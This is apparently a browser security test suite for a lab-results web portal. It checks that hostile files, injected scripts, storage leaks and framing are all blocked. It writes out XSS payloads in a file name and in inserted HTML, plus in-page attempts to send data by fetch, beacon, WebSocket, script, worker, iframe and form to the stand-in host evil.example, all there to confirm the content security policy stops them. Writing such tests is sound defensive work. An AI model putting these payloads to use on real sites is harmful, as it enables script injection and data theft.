#!/usr/bin/env node
// What someone hostile would try, against the real built site in a real
// browser: files that carry script, code injected into the page, a framing
// site, a look into the browser's storage and at everything that is sent.
import { readFileSync } from "node:fs";
import { createServer } from "node:http";
import { join } from "node:path";
import * as XLSX from "xlsx";
import { headerProblems } from "../scripts/check-headers.mjs";
import { FIX, openPage, root, suite } from "./lib.mjs";

await suite("security", async ({ check, site, browser }) => {
  const fresh = async (options) => openPage(await browser.newContext({ locale: "en-GB" }), site.url, options);

  const files = async () => {
    // 1. Normal use: every format loads and every screen opens without a violation.
    const a = await fresh();
    for (const f of ["sample_lab_results.xlsx", "realistic_lab_results.xlsx", "realistic_blood_cp1251.csv", "realistic_urine.numbers"]) {
      await a.page.reload();
      await a.open(f);
      check(`loads ${f}`, await a.loaded().then(() => true, () => false));
    }
    for (const s of ["Markers", "Trends", "Report", "Cabinet"]) await a.go(s);
    check("normal use: no violations, errors or outside requests", a.bad.length === 0, a.bad.join(" | "));
    await a.page.context().close();
  };

  const hostile = async () => {
    // 2. Hostile files: nothing executes, nothing is requested, payloads show as text.
    const a = await fresh();
    const { page } = a;
    const list = [
      FIX("hostile_markup.xlsx"),
      FIX("hostile_html.xls"),
      { name: `<img src=x onerror="window.__xss=11">.xlsx`, mimeType: "application/octet-stream", buffer: readFileSync(FIX("hostile_markup.xlsx")) },
    ];
    let text = "";
    for (const f of list) {
      const label = typeof f === "string" ? f.split("/").pop() : "hostile file name";
      await page.reload();
      await page.setInputFiles("input[type=file]", f);
      check(`hostile: ${label} handled`, await a.loaded().then(() => true, () => false));
      await a.go("Markers");
      await page.locator(".pick button").first().waitFor();
      for (const g of await page.locator(".pick button").all()) {
        await g.click();
        text += await page.locator("body").innerText();
      }
      await page.locator(".op li button").first().click();
      await page.locator(".dt").waitFor();
      text += await page.locator("body").innerText();
      for (const s of ["Trends", "Report", "Cabinet"]) {
        await a.go(s);
        await page.waitForTimeout(150);
      }
    }
    check("hostile: markup is shown as text", text.includes("<img src=x onerror="), "payload text not found");
    check("hostile: no payload executed", (await page.evaluate(() => window.__xss ?? null)) === null && a.asked.length === 0);
    check("hostile: nothing sent, nothing blocked", a.bad.length === 0 && a.api.every((x) => !x.body), a.bad.join(" | "));

    // 3. An oversized file is refused (generated here to keep the repo small).
    const rows = [["Marker EN", "Reference", "2025-01-01"], ...Array.from({ length: 6_000 }, (_, i) => [`M${i}`, "<1", 0.5])];
    const wb = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(wb, XLSX.utils.aoa_to_sheet(rows), "Blood");
    await page.reload();
    await page.setInputFiles("input[type=file]", { name: "too_many_rows.xlsx", mimeType: "application/octet-stream", buffer: XLSX.write(wb, { type: "buffer", bookType: "xlsx" }) });
    const alert = await page.locator("[role=alert]", { hasText: "too big" }).innerText().catch(() => "");
    check("an oversized file is refused", /too big/i.test(alert), alert);
    await page.context().close();
  };

  const injected = async () => {
    // 4. Code running in the page can't send data to another site, inject HTML, or eval.
    const a = await fresh({ expect: /./ });
    const { page } = a;
    const answers = [];
    page.on("response", (r) => !r.url().startsWith(site.url) && !/^(data|blob):/.test(r.url()) && answers.push(r.url()));
    await page.evaluate(() => {
      window.__v = [];
      window.addEventListener("securitypolicyviolation", (e) => window.__v.push(`${e.violatedDirective} ${e.blockedURI}`));
      // Scheduled so it runs from the page's own event loop (DevTools evaluation is exempt from some checks).
      setTimeout(async () => {
        const r = {};
        try { await fetch("https://evil.example/f"); r.fetch = "sent"; } catch { r.fetch = "blocked"; }
        navigator.sendBeacon("https://evil.example/b", "data");
        const img = new Image(); img.src = "https://evil.example/i.gif";
        try { new WebSocket("wss://evil.example/w"); } catch { /* blocked */ }
        try { document.body.insertAdjacentHTML("beforeend", "<img src=x onerror='window.__xss=1'>"); r.html = "inserted"; } catch { r.html = "blocked"; }
        try { eval("1"); r.eval = "ran"; } catch { r.eval = "blocked"; }
        try { const s = document.createElement("script"); s.src = "https://evil.example/s.js"; document.head.append(s); r.script = "added"; } catch { r.script = "blocked"; }
        try { const s = document.createElement("script"); s.src = "/api/session"; document.head.append(s); r.api = "added"; } catch { r.api = "blocked"; }
        try { new Worker("https://evil.example/w.js"); r.worker = "added"; } catch { r.worker = "blocked"; }
        const st = document.createElement("style"); st.textContent = "body{background:url(https://evil.example/css)}"; document.head.append(st);
        const fr = document.createElement("iframe"); fr.src = "https://evil.example/frame"; document.body.append(fr);
        const form = document.createElement("form"); form.action = "https://evil.example/form"; form.method = "post"; form.target = "_blank"; document.body.append(form); form.submit();
        window.__attacks = r;
      }, 0);
    });
    await page.waitForFunction(() => window.__attacks && window.__v.some((x) => x.startsWith("form-action")));
    const r = await page.evaluate(() => window.__attacks);
    const v = await page.evaluate(() => window.__v);
    // Each attempt must be stopped by the CSP itself (a network failure alone doesn't count).
    const by = (dir, url) => v.some((x) => x.startsWith(dir) && x.includes(url));
    for (const [what, ok] of [
      ["fetch", r.fetch === "blocked" && by("connect-src", "evil.example/f")], ["sendBeacon", by("connect-src", "evil.example/b")], ["an image beacon", by("img-src", "evil.example/i.gif")],
      ["WebSocket", by("connect-src", "evil.example/w")], ["injected HTML (Trusted Types)", r.html === "blocked"], ["eval", r.eval === "blocked"], ["an outside script", r.script === "blocked"],
      ["a script address outside /assets/", r.api === "blocked"], ["an outside worker", r.worker === "blocked"], ["an injected stylesheet", by("style-src", "")], ["a frame", by("frame-src", "evil.example")], ["a form", by("form-action", "")],
    ]) check(`${what} is blocked by the policy`, ok, `${JSON.stringify(r)} ${v.join(", ")}`);
    check("nothing reached the network", answers.length === 0, answers.join(" "));
    await page.context().close();
  };

  const stored = async () => {
    // 5. The cabinet: only ciphertext leaves the page or lies on the device.
    const a = await fresh();
    const { page } = a;
    const PW = "four quiet green turtles";
    await a.open("sample_lab_results.xlsx");
    await a.loaded();
    const key = await a.create("Olena-Kvitka", PW, true);
    await a.loaded();
    await a.go("Cabinet");
    await a.saved();
    const secrets = ["olena", "kvitka", PW, "turtles", key, key.replaceAll("-", ""), "Cholesterol", "Холестерин", "sample_lab", "4.74", "2026-04-22"];
    const sent = a.api.map((x) => `${x.path} ${x.body}`).join("\n");
    const leaks = (t) => secrets.filter((s) => t.toLowerCase().includes(s.toLowerCase()));
    check("nothing readable is sent to the server", a.api.some((x) => x.path.endsWith("/create")) && leaks(sent).length === 0, leaks(sent).join());
    const onDevice = await page.evaluate(async () => {
      const db = await new Promise((ok) => { const r = indexedDB.open("analiznyk-cabinet", 1); r.onsuccess = () => ok(r.result); });
      const copy = await new Promise((ok) => { const g = db.transaction("copy").objectStore("copy").get("me"); g.onsuccess = () => ok(g.result); });
      const caught = await crypto.subtle.exportKey("raw", copy.key).then(() => "exported", () => "refused");
      const kept = [];
      for (const n of await caches.keys()) for (const r of await (await caches.open(n)).keys()) kept.push(new URL(r.url).pathname);
      return { fields: Object.keys(copy).sort().join(), text: JSON.stringify(copy), caught, kept, local: JSON.stringify(localStorage), session: JSON.stringify(sessionStorage), cookie: document.cookie, address: location.href, state: JSON.stringify(history.state) };
    });
    check("the copy on the device is encrypted", onDevice.fields === "id,key,sealed" && leaks(onDevice.text).length === 0, onDevice.fields + leaks(onDevice.text));
    check("its key can't be taken out of the browser", onDevice.caught === "refused");
    check("no results in settings, the address, the history or script-readable cookies", leaks(onDevice.local + onDevice.session + onDevice.address + onDevice.state).length === 0 && onDevice.cookie === "", JSON.stringify([onDevice.local, onDevice.cookie, onDevice.address, onDevice.state]));
    check("the offline copy never holds server answers", !onDevice.kept.some((x) => x.startsWith("/api")), onDevice.kept.filter((x) => x.startsWith("/api")).join());
    const [cookie] = await page.context().cookies();
    check("the session cookie is closed to scripts and other sites", cookie?.httpOnly && cookie.secure && cookie.sameSite === "Strict" && cookie.name.startsWith("__Host-"), JSON.stringify({ ...cookie, value: "" }));
    const rows = JSON.stringify((await site.db.run("SELECT * FROM accounts")).rows) + JSON.stringify((await site.db.run("SELECT * FROM sessions")).rows);
    check("the server's database holds nothing readable", rows.length > 1000 && leaks(rows).length === 0 && !rows.includes(cookie.value), leaks(rows).join());
    check("cabinet: no violations, errors or outside requests", a.bad.length === 0, a.bad.join(" | "));
    await page.context().close();
  };

  const framed = async () => {
    // 6. Headers and clickjacking, with and without them.
    const res = await fetch(`${site.url}/`);
    const problems = headerProblems(res.headers, await res.text(), { https: false });
    check("the generated headers pass check-headers", problems.length === 0, problems.join("; "));
    const html = readFileSync(join(root, "dist/index.html"));
    const other = createServer((req, r) => {
      r.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      r.end(req.url === "/bare" ? html : `<!doctype html><iframe src="${req.url === "/frame" ? site.url : "/bare"}" width="900" height="700"></iframe>`);
    });
    await new Promise((ok) => other.listen(0, "127.0.0.1", ok));
    const origin = `http://localhost:${other.address().port}`;
    const bare = await fetch(`${origin}/bare`);
    check("check-headers flags a host without headers", headerProblems(bare.headers, await bare.text(), { https: false }).length >= 5);
    const page = await (await browser.newContext()).newPage();
    const inner = async (path, look) => {
      await page.goto(origin + path);
      await page.waitForTimeout(400);
      const f = page.frames().find((x) => x !== page.mainFrame());
      return f ? f.evaluate(look).catch(() => "refused") : "refused";
    };
    check("another site can't frame the portal", (await inner("/frame", () => (document.getElementById("root") ? "shown" : "refused"))) === "refused");
    const display = await inner("/frame-bare", () => getComputedStyle(document.documentElement).display);
    check("…and a framed copy without headers shows nothing", display === "none", display);
    await page.context().close();
    other.close();
  };

  await Promise.all([files(), hostile(), injected(), stored(), framed()]);
});
